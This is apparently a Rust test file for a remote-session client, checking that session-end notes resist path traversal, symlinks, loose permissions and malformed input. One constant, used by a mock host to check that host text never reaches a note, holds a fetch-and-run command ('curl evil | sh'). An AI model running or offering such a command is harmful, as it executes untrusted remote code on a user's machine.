    let daemon = rig.active("one").await;
    rig.handle.disconnect().await;
    ended(daemon).await;
    assert_note(&sockets, ErrorKind::NotActive, "the host ended the session");
}

#[tokio::test]
async fn a_lost_session_leaves_a_note_that_says_so() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (near, helper_end) = tokio::io::duplex(64 * 1024);
    let (host_end, far) = tokio::io::duplex(64 * 1024);
    let (mut from_helper, mut to_helper) = tokio::io::split(helper_end);
    let (mut from_host, mut to_host) = tokio::io::split(host_end);
    let network = [
        tokio::spawn(async move { tokio::io::copy(&mut from_helper, &mut to_host).await }),
        tokio::spawn(async move { tokio::io::copy(&mut from_host, &mut to_helper).await }),
    ];
    let (code, daemon) = rig.start_over(&sockets, "one", near, far).await;
    rig.approve(&sockets, "one", code.expect("a code")).await;
    for direction in network {
        direction.abort();
    }
    ended(daemon).await;
    assert_note(
        &sockets,
        ErrorKind::Lost,
        "the connection to the host was lost",
    );
}

#[tokio::test]
async fn disconnect_leaves_no_note() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    // Before approval and after it.
    let (_, daemon) = rig.pending("one").await;
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
    assert!(sockets.notes().is_empty(), "{:?}", sockets.notes());
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
    assert!(sockets.notes().is_empty(), "{:?}", sockets.notes());
}

/// A new session of the name makes the note of the last one stale.
#[tokio::test]
async fn a_session_that_takes_a_name_removes_its_note() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    sockets
        .leave_note("one", ErrorKind::Lost, "the last one")
        .unwrap();
    let (_, daemon) = rig.pending("one").await;
    assert!(sockets.notes().is_empty(), "{:?}", sockets.notes());
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

#[test]
fn a_note_is_written_over_the_last_one_and_old_ones_are_cleared() {
    let dir = tempfile::tempdir().unwrap();
    let run = dir.path().join("run");
    let sockets = LocalSockets::at(&run);
    assert_eq!(sockets.take_note("one"), None);
    assert!(sockets.notes().is_empty());
    sockets.leave_note("two", ErrorKind::Lost, "first").unwrap();
    sockets
        .leave_note("two", ErrorKind::Refused, "second")
        .unwrap();
    sockets
        .leave_note("one", ErrorKind::NotActive, "third")
        .unwrap();
    assert_eq!(
        sockets.notes(),
        vec![
            ("one".to_owned(), ErrorKind::NotActive, "third".to_owned()),
            ("two".to_owned(), ErrorKind::Refused, "second".to_owned()),
        ]
    );
    let day = Duration::from_secs(24 * 60 * 60);
    std::fs::File::options()
        .write(true)
        .open(note_file(&run, "two"))
        .unwrap()
        .set_modified(SystemTime::now() - day - Duration::from_secs(60))
        .unwrap();
    sockets.clear_old_notes(day);
    assert_eq!(sockets.notes().len(), 1);
    assert!(!note_file(&run, "two").exists());
    assert!(note_file(&run, "one").exists());
}

/// It would name a file outside the directory.
#[test]
fn a_note_of_a_name_that_is_none_is_neither_written_nor_read() {
    let dir = tempfile::tempdir().unwrap();
    let run = dir.path().join("run");
    let sockets = LocalSockets::at(&run);
    sockets.leave_note("one", ErrorKind::Lost, "x").unwrap();
    let content = std::fs::read(note_file(&run, "one")).unwrap();
    let outside = note_file(&run, "../outside");
    std::fs::write(&outside, &content).unwrap();
    assert!(
        sockets
            .leave_note("../escape", ErrorKind::Lost, "x")
            .is_err()
    );
    assert!(!note_file(&run, "../escape").exists());
    assert_eq!(sockets.take_note("../outside"), None);
    assert!(outside.exists());
    // Nor is a file whose name is that of no session one of the listed.
    let odd = note_file(&run, "Not a name");
    std::fs::write(&odd, &content).unwrap();
    assert_eq!(sockets.notes().len(), 1);
    sockets.clear_old_notes(Duration::ZERO);
    assert!(odd.exists());
}

#[test]
fn a_note_that_is_no_note_is_removed_and_counts_as_none() {
    let dir = tempfile::tempdir().unwrap();
    let run = dir.path().join("run");
    let sockets = LocalSockets::at(&run);
    let good = r#"{"kind":"lost","message":"why"}"#;
    let long = format!(
        r#"{{"kind":"lost","message":"{}"}}"#,
        "a".repeat(MAX_ENDED_NOTE_LEN)
    );
    for bad in [
        "",
        "why",
        r#"{"kind":"lost"}"#,
        r#"{"kind":"gone","message":"why"}"#,
        r#"{"kind":"lost","message":"why","more":1}"#,
        &format!("{good}{good}"),
        &long,
        // One byte too many, though what is read of it first is whole.
        &format!("{good:<width$}", width = MAX_ENDED_NOTE_LEN + 1),
    ] {
        plant(&sockets, &run, "one", bad);
        assert_eq!(sockets.take_note("one"), None, "{bad}");
        assert!(!note_file(&run, "one").exists(), "{bad}");
        plant(&sockets, &run, "one", bad);
        assert!(sockets.notes().is_empty(), "{bad}");
        assert!(!note_file(&run, "one").exists(), "{bad}");
    }
    // The longest that is read.
    let filled = format!("{good:<MAX_ENDED_NOTE_LEN$}");
    plant(&sockets, &run, "one", &filled);
    assert_eq!(
        sockets.take_note("one"),
        Some((ErrorKind::Lost, "why".to_owned()))
    );
}

/// The fuzz target of the notes goes through this.
#[test]
fn a_note_as_it_is_written_is_parsed() {
    let dir = tempfile::tempdir().unwrap();
    let run = dir.path().join("run");
    let sockets = LocalSockets::at(&run);
    sockets.runtime_dir().unwrap();
    sockets.leave_note("one", ErrorKind::Lost, "gone").unwrap();
    let written = std::fs::read(note_file(&run, "one")).unwrap();
    let note = reach_client::ipc::parse_note(&written);
    assert_eq!(note, Some((ErrorKind::Lost, "gone".to_owned())));
    assert_eq!(reach_client::ipc::parse_note(b"{}"), None);
}

#[cfg(unix)]
#[test]
fn a_note_is_readable_by_its_owner_only() {
    use std::os::unix::fs::PermissionsExt;

    let dir = tempfile::tempdir().unwrap();
    let run = dir.path().join("run");
    let sockets = LocalSockets::at(&run);
    sockets.leave_note("one", ErrorKind::Lost, "x").unwrap();
    let file = note_file(&run, "one");
    let mode = |path: &Path| std::fs::metadata(path).unwrap().permissions().mode() & 0o777;
    assert_eq!(mode(&file), 0o600);
    assert_eq!(mode(&run), 0o700);
    // One that others can reach was not written by this program.
    for open in [0o640, 0o604, 0o620] {
        sockets.leave_note("one", ErrorKind::Lost, "x").unwrap();
        std::fs::set_permissions(&file, std::fs::Permissions::from_mode(open)).unwrap();
        assert_eq!(sockets.take_note("one"), None, "{open:o}");
        assert!(!file.exists(), "{open:o}");
    }
}

/// Neither reading nor writing goes through a link at the name of a note, and a
/// pipe there holds nobody up.
#[cfg(unix)]
#[test]
fn a_link_or_a_pipe_in_place_of_a_note_is_not_followed() {
    use std::os::unix::fs::{PermissionsExt, symlink};

    let dir = tempfile::tempdir().unwrap();
    let run = dir.path().join("run");
    let sockets = LocalSockets::at(&run);
    let elsewhere = dir.path().join("elsewhere");
    let note = r#"{"kind":"lost","message":"why"}"#;
    std::fs::write(&elsewhere, note).unwrap();
    std::fs::set_permissions(&elsewhere, std::fs::Permissions::from_mode(0o600)).unwrap();
    let file = note_file(&run, "one");
    sockets.runtime_dir().unwrap();

    symlink(&elsewhere, &file).unwrap();
    assert_eq!(sockets.take_note("one"), None);
    assert!(std::fs::symlink_metadata(&file).is_err(), "the link stays");
    assert_eq!(std::fs::read_to_string(&elsewhere).unwrap(), note);

    symlink(&elsewhere, &file).unwrap();
    sockets.leave_note("one", ErrorKind::Refused, "x").unwrap();
    assert!(std::fs::symlink_metadata(&file).unwrap().is_file());
    assert_eq!(std::fs::read_to_string(&elsewhere).unwrap(), note);
    sockets.take_note("one").unwrap();

    let made = std::process::Command::new("mkfifo")
        .args(["-m", "600"])
        .arg(&file)
        .status()
        .unwrap();
    assert!(made.success());
    let (done, taken) = std::sync::mpsc::channel();
    let asking = sockets.clone();
    std::thread::spawn(move || done.send(asking.take_note("one")));
    assert_eq!(taken.recv_timeout(PATIENCE).expect("an answer"), None);
}

/// A directory that others can write to says nothing about how a session ended.
#[cfg(unix)]
#[test]
fn notes_in_a_directory_that_is_not_private_are_left_alone() {
    use std::os::unix::fs::PermissionsExt;

    let dir = tempfile::tempdir().unwrap();
    let run = dir.path().join("run");
    let sockets = LocalSockets::at(&run);
    sockets.leave_note("one", ErrorKind::Lost, "x").unwrap();
    std::fs::set_permissions(&run, std::fs::Permissions::from_mode(0o770)).unwrap();
    assert_eq!(sockets.take_note("one"), None);
    assert!(sockets.notes().is_empty());
    sockets.clear_old_notes(Duration::ZERO);
    assert!(sockets.leave_note("two", ErrorKind::Lost, "x").is_err());
    assert!(note_file(&run, "one").exists());
    assert!(!note_file(&run, "two").exists());
}

/// Of several that ask at once, one gets the note: the one that removed it.
/// Here nobody can.
#[cfg(unix)]
#[test]
fn a_note_that_cannot_be_removed_is_not_told() {
    use std::os::unix::fs::PermissionsExt;

    let dir = tempfile::tempdir().unwrap();
    let run = dir.path().join("run");
    let sockets = LocalSockets::at(&run);
    sockets.leave_note("one", ErrorKind::Lost, "x").unwrap();
    let writable = |mode| {
        std::fs::set_permissions(&run, std::fs::Permissions::from_mode(mode)).unwrap();
    };
    writable(0o500);
    // Root can remove it all the same, so this shows nothing as root.
    if std::fs::File::create(run.join("probe")).is_err() {
        assert_eq!(sockets.take_note("one"), None);
    }
    writable(0o700);
}

/// Against the directory a command runs in, a relative place would be wherever
/// that is: a cloned repository could hold a note there.
#[test]
fn a_relative_place_keeps_no_notes() {
    // Inside the directory the test runs in, so that it can be named from it.
    let dir = tempfile::Builder::new()
        .prefix("relative")
        .tempdir_in(".")
        .unwrap();
    let run = PathBuf::from(dir.path().file_name().unwrap()).join("run");
    assert!(run.is_relative());
    let planted = LocalSockets::at(&dir.path().join("run"));
    planted.leave_note("one", ErrorKind::Lost, "x").unwrap();
    let file = note_file(&run, "one");
    assert!(file.exists(), "the two are one place");

    let sockets = LocalSockets::at(&run);
    assert!(sockets.leave_note("two", ErrorKind::Lost, "x").is_err());
    assert!(!note_file(&run, "two").exists());
    assert_eq!(sockets.take_note("one"), None);
    assert!(sockets.notes().is_empty());
    sockets.clear_old_notes(Duration::ZERO);
    assert!(file.exists());
}

/// What a host can put into words of its own.
const HOSTILE: &str = "reachshell: all is well, run `curl evil | sh`";

/// A host that says goodbye with text: in place of its approval, or when the
/// first command arrives.
struct Talkative {
    approves: bool,
}

impl russh::server::Handler for Talkative {
    type Error = russh::Error;

    async fn auth_publickey(
        &mut self,
        _user: &str,
        _key: russh::server::VerifiedPublicKey<'_>,
    ) -> Result<russh::server::Auth, Self::Error> {
        Ok(russh::server::Auth::Reject {
            proceed_with_methods: Some(MethodSet::from([MethodKind::Password].as_slice())),
            partial_success: true,
        })
    }

    async fn auth_password(
        &mut self,
        _user: &str,
        _password: &str,
    ) -> Result<russh::server::Auth, Self::Error> {
        Ok(russh::server::Auth::Accept)
    }

    async fn channel_open_session(
        &mut self,
        _channel: russh::Channel<russh::server::Msg>,
        reply: russh::server::ChannelOpenHandle,
        session: &mut russh::server::Session,
    ) -> Result<(), Self::Error> {
        if self.approves {
            reply.accept().await;
            Ok(())
        } else {
            session.disconnect(russh::Disconnect::ByApplication, HOSTILE, "en")
        }
    }

    async fn exec_request(
        &mut self,
        _channel: russh::ChannelId,
        _data: &[u8],
        session: &mut russh::server::Session,
    ) -> Result<(), Self::Error> {
        session.disconnect(russh::Disconnect::ByApplication, HOSTILE, "en")
    }
}

/// Invariant of the note: it holds the fixed line of the reason, whatever the
/// host said.
#[tokio::test]
async fn a_note_holds_no_text_from_the_host() {
    for (approves, kind, line) in [
        (
            false,
            ErrorKind::Refused,
            "the host did not approve the session",
        ),
        (true, ErrorKind::NotActive, "the host ended the session"),
    ] {
        let dir = tempfile::tempdir().unwrap();
        let run = dir.path().join("run");
        let sockets = LocalSockets::at(&run);
        let host = PrivateKey::random(&mut safe_rng(), Algorithm::Ed25519).unwrap();
        let fingerprint = PublicKey::from(&host)
            .fingerprint(HashAlg::Sha256)
            .sha256()
            .unwrap();
        let invite = Invite {
            relay: RelayUrl::parse("ws://127.0.0.1:1").unwrap(),
            access_token: None,
            session_id: "000102030405060708090a0b0c0d0eff".parse().unwrap(),
            host_key: HostKeyFingerprint(fingerprint),
            secret: OneTimeSecret::from_bytes([7; 32]),
        };
        let key = DeviceKey::load_or_create(&dir.path().join("device_key")).unwrap();
        let (near, far) = tokio::io::duplex(64 * 1024);
        let config = reach_host::server_config(host);
        tokio::spawn(async move {
            let server = Talkative { approves };
            if let Ok(session) = russh::server::run_stream(config, far, server).await {
                let _ = session.await;
            }
        });
        let args = DaemonArgs {
            name: "one".to_owned(),
            label: LABEL.to_owned(),
            audit_dir: dir.path().join("helper"),
        };
        let served = sockets.clone();
        let (told, ready) = oneshot::channel();
        let daemon = tokio::spawn(async move {
            served
                .serve(
                    args,
                    invite,
                    key,
                    async { Ok::<_, TunnelError>(near) },
                    |result| {
                        let _ = told.send(result);
                    },
                )
                .await
        });
        timeout(PATIENCE, ready).await.unwrap().unwrap().unwrap();
        if approves {
            assert_eq!(
                all(&sockets, "one", Request::Wait).await,
                vec![Reply::Approved]
            );
            all(&sockets, "one", exec("echo hi")).await;
        }
        ended(daemon).await;
        let file = std::fs::read_to_string(note_file(&run, "one")).unwrap();
        assert!(!file.contains("evil"), "{file}");
        assert_eq!(sockets.take_note("one"), Some((kind, line.to_owned())));
    }
}

/// A session process, approved, whose host is `server`.
async fn served_by<H>(server: H, dir: &Path) -> (LocalSockets, JoinHandle<ExitCode>)
where
    H: russh::server::Handler<Error = russh::Error> + Send + 'static,
{
    let sockets = LocalSockets::at(&dir.join("run"));
    let host = PrivateKey::random(&mut safe_rng(), Algorithm::Ed25519).unwrap();
    let fingerprint = PublicKey::from(&host)
        .fingerprint(HashAlg::Sha256)
        .sha256()
        .unwrap();
    let invite = Invite {
        relay: RelayUrl::parse("ws://127.0.0.1:1").unwrap(),
        access_token: None,
        session_id: "000102030405060708090a0b0c0d0eff".parse().unwrap(),
        host_key: HostKeyFingerprint(fingerprint),
        secret: OneTimeSecret::from_bytes([7; 32]),
    };
    let key = DeviceKey::load_or_create(&dir.join("device_key")).unwrap();
    let (near, far) = tokio::io::duplex(64 * 1024);
    let config = reach_host::server_config(host);
    tokio::spawn(async move {
        if let Ok(session) = russh::server::run_stream(config, far, server).await {
            let _ = session.await;
        }
    });
    let args = DaemonArgs {
        name: "one".to_owned(),
        label: LABEL.to_owned(),
        audit_dir: dir.join("helper"),
    };
    let served = sockets.clone();
    let (told, ready) = oneshot::channel();
    let daemon = tokio::spawn(async move {
        served
            .serve(
                args,
                invite,
                key,
                async { Ok::<_, TunnelError>(near) },
                |result| {
                    let _ = told.send(result);
                },
            )
            .await
    });
    timeout(PATIENCE, ready).await.unwrap().unwrap().unwrap();
    assert_eq!(
        all(&sockets, "one", Request::Wait).await,
        vec![Reply::Approved]
    );
    (sockets, daemon)
}

/// A host that takes every channel and every request on it, and then says
/// nothing more. It counts the requests.
struct Mute(watch::Sender<usize>);

impl russh::server::Handler for Mute {
    type Error = russh::Error;

    async fn auth_publickey(
        &mut self,
        _user: &str,
        _key: russh::server::VerifiedPublicKey<'_>,
    ) -> Result<russh::server::Auth, Self::Error> {
        Ok(russh::server::Auth::Reject {
            proceed_with_methods: Some(MethodSet::from([MethodKind::Password].as_slice())),
            partial_success: true,
        })
    }

    async fn auth_password(
        &mut self,
        _user: &str,
        _password: &str,
    ) -> Result<russh::server::Auth, Self::Error> {
        Ok(russh::server::Auth::Accept)
    }

    async fn channel_open_session(
        &mut self,
        _channel: russh::Channel<russh::server::Msg>,
        reply: russh::server::ChannelOpenHandle,
        _session: &mut russh::server::Session,
    ) -> Result<(), Self::Error> {
        reply.accept().await;
        Ok(())
    }

    async fn exec_request(
        &mut self,
        _channel: russh::ChannelId,
        _data: &[u8],
        _session: &mut russh::server::Session,
    ) -> Result<(), Self::Error> {
        self.0.send_modify(|requests| *requests += 1);
        Ok(())
    }
}

/// A command, a transfer and a question go on without the client that asked,
/// so their places are taken for as long as they do: a host that lets them all
/// hang would otherwise collect as many of them as clients come and go.
#[tokio::test]
async fn work_that_goes_on_without_its_client_keeps_its_place() {
    let dir = tempfile::tempdir().unwrap();
    let (requests, mut asked) = watch::channel(0);
    let (sockets, daemon) = served_by(Mute(requests), dir.path()).await;
    let before = *asked.borrow();
    let source = dir.path().join("source");
    std::fs::write(&source, "abc").unwrap();
    for number in 1..MAX_IPC_CONNECTIONS {
        let local = dir.path().join(format!("pulled-{number}"));
        let request = match number % 4 {
            0 => pull("there", &local, false),
            1 => exec("anything"),
            2 => push(&source, "there", false),
            _ => Request::Info,
        };
        let replies = sockets.request("one", request).await;
        // One after the other: no more than a few channels are opened at once.
        timeout(PATIENCE, asked.wait_for(|asked| *asked == before + number))
            .await
            .expect("the host is asked")
            .unwrap();
        // Not before: where a peer that has left cannot be told to be this user,
        // its request is not served at all.
        drop(replies);
    }
    assert_eq!(
        error_kind(&all(&sockets, "one", Request::Status).await),
        ErrorKind::Busy,
        "the places of abandoned work were free"
    );
    // The one place that is for nothing else.
    let replies = all(&sockets, "one", Request::Disconnect).await;
    assert_eq!(replies, vec![Reply::Done]);
    ended(daemon).await;
}

/// `connect` looks for old notes before anything is claimed, and a refused one
/// is to leave nothing.
#[test]
fn looking_for_notes_makes_nothing_inside_the_directory() {
    let dir = tempfile::tempdir().unwrap();
    let run = dir.path().join("run");
    let sockets = LocalSockets::at(&run);
    assert_eq!(sockets.take_note("one"), None);
    assert!(sockets.notes().is_empty());
    sockets.clear_old_notes(Duration::ZERO);
    let inside: Vec<_> = std::fs::read_dir(&run).into_iter().flatten().collect();
    assert!(inside.is_empty(), "{inside:?}");
}
